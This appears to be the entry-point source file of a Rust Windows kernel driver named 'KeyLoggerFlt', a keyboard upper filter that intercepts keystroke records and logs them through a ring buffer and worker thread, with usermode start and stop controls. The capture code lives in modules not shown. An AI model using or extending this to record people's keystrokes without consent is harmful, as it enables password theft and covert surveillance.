// KeyLoggerFlt — WDM keyboard upper-filter driver.
//
// Loads via INF as an UpperFilter on the Keyboard class GUID. For every PnP
// keyboard arrival, AddDevice creates a filter device object and attaches it
// above kbdclass. IRP_MJ_READ requests are forwarded with a completion routine
// that snoops KEYBOARD_INPUT_DATA records on the way back up. A separate
// control device exposes START/STOP IOCTLs to usermode.

#![no_std]
#![no_main]
#![allow(non_snake_case)]
#![allow(clippy::missing_safety_doc)]

extern crate alloc;
extern crate wdk_panic;

use core::ptr;
use core::sync::atomic::{AtomicBool, AtomicPtr, Ordering};

use wdk_alloc::WdkAllocator;
use wdk_sys::{
    ntddk::*,
    *,
};

#[global_allocator]
static GLOBAL_ALLOCATOR: WdkAllocator = WdkAllocator;

mod control_device;
mod device_extension;
mod filter;
mod log_writer;
mod ring_buffer;
mod wdm;

use ring_buffer::RingBuffer;
use wdm::{DeviceObject, DriverObject};

// ---- Pool tag ('KLog' little-endian) ----------------------------------------
pub const POOL_TAG: u32 = u32::from_le_bytes(*b"goLK");

// ---- IRP_MJ_* constants (wdk-sys exposes these but as ULONG; we want usize)
const IRP_MJ_CREATE_IDX:        usize = 0x00;
const IRP_MJ_CLOSE_IDX:         usize = 0x02;
const IRP_MJ_READ_IDX:          usize = 0x03;
const IRP_MJ_DEVICE_CONTROL_IDX:usize = 0x0E;
const IRP_MJ_POWER_IDX:         usize = 0x16;
const IRP_MJ_PNP_IDX:           usize = 0x1B;

// ---- Globals ---------------------------------------------------------------

pub static G_RECORDING: AtomicBool = AtomicBool::new(false);
pub static G_RING: AtomicPtr<RingBuffer> = AtomicPtr::new(ptr::null_mut());

pub static mut G_WORKER_EVENT: KEVENT = unsafe { core::mem::zeroed() };
pub static mut G_STOP_EVENT: KEVENT = unsafe { core::mem::zeroed() };

pub static G_WORKER_THREAD: AtomicPtr<core::ffi::c_void> = AtomicPtr::new(ptr::null_mut());
pub static G_CONTROL_DEVICE: AtomicPtr<DeviceObject> = AtomicPtr::new(ptr::null_mut());

// ---- DriverEntry -----------------------------------------------------------
#[export_name = "DriverEntry"]
pub unsafe extern "system" fn driver_entry(
    driver_object: *mut DRIVER_OBJECT,
    _registry_path: *mut UNICODE_STRING,
) -> NTSTATUS {
    let driver = &mut *(driver_object as *mut DriverObject);

    // Dispatch table — every IRP defaults to pass-through; specific ones get
    // dedicated handlers.
    for slot in driver.MajorFunction.iter_mut() {
        *slot = Some(filter::dispatch_pass_through);
    }
    driver.MajorFunction[IRP_MJ_READ_IDX]           = Some(filter::dispatch_read);
    driver.MajorFunction[IRP_MJ_PNP_IDX]            = Some(filter::dispatch_pnp);
    driver.MajorFunction[IRP_MJ_POWER_IDX]          = Some(filter::dispatch_power);
    driver.MajorFunction[IRP_MJ_DEVICE_CONTROL_IDX] = Some(control_device::dispatch_ioctl);
    driver.MajorFunction[IRP_MJ_CREATE_IDX]         = Some(control_device::dispatch_create_close);
    driver.MajorFunction[IRP_MJ_CLOSE_IDX]          = Some(control_device::dispatch_create_close);

    if !driver.DriverExtension.is_null() {
        (*driver.DriverExtension).AddDevice = Some(filter::add_device);
    }
    driver.DriverUnload = Some(driver_unload);

    // Ring buffer in NonPagedPoolNx
    let ring = ExAllocatePool2(
        POOL_FLAG_NON_PAGED,
        core::mem::size_of::<RingBuffer>() as u64,
        POOL_TAG,
    ) as *mut RingBuffer;
    if ring.is_null() {
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    (*ring).init();
    G_RING.store(ring, Ordering::Release);

    // Sync primitives
    KeInitializeEvent(
        ptr::addr_of_mut!(G_WORKER_EVENT),
        _EVENT_TYPE::SynchronizationEvent,
        FALSE as u8,
    );
    KeInitializeEvent(
        ptr::addr_of_mut!(G_STOP_EVENT),
        _EVENT_TYPE::NotificationEvent,
        FALSE as u8,
    );

    // Control device
    let status = control_device::create(driver_object);
    if !nt_success(status) {
        cleanup_globals();
        return status;
    }

    // Worker thread
    let mut thread_handle: HANDLE = ptr::null_mut();
    let status = PsCreateSystemThread(
        &mut thread_handle,
        THREAD_ALL_ACCESS,
        ptr::null_mut(),
        ptr::null_mut(),
        ptr::null_mut(),
        Some(log_writer::worker_thread),
        ptr::null_mut(),
    );
    if !nt_success(status) {
        control_device::destroy();
        cleanup_globals();
        return status;
    }

    let mut thread_obj: PVOID = ptr::null_mut();
    let _ = ObReferenceObjectByHandle(
        thread_handle,
        THREAD_ALL_ACCESS,
        ptr::null_mut(),
        _MODE::KernelMode as i8,
        &mut thread_obj,
        ptr::null_mut(),
    );
    ZwClose(thread_handle);
    G_WORKER_THREAD.store(thread_obj, Ordering::Release);

    STATUS_SUCCESS
}

// ---- DriverUnload ----------------------------------------------------------
unsafe extern "C" fn driver_unload(_driver_object: *mut DriverObject) {
    G_RECORDING.store(false, Ordering::Release);

    KeSetEvent(ptr::addr_of_mut!(G_STOP_EVENT), 0, FALSE as u8);
    KeSetEvent(ptr::addr_of_mut!(G_WORKER_EVENT), 0, FALSE as u8);

    let thread_obj = G_WORKER_THREAD.swap(ptr::null_mut(), Ordering::AcqRel);
    if !thread_obj.is_null() {
        KeWaitForSingleObject(
            thread_obj,
            _KWAIT_REASON::Executive,
            _MODE::KernelMode as i8,
            FALSE as u8,
            ptr::null_mut(),
        );
        ObfDereferenceObject(thread_obj);
    }

    control_device::destroy();
    cleanup_globals();
}

unsafe fn cleanup_globals() {
    let ring = G_RING.swap(ptr::null_mut(), Ordering::AcqRel);
    if !ring.is_null() {
        ExFreePoolWithTag(ring as *mut _, POOL_TAG);
    }
}

#[inline(always)]
pub fn nt_success(status: NTSTATUS) -> bool {
    status >= 0
}
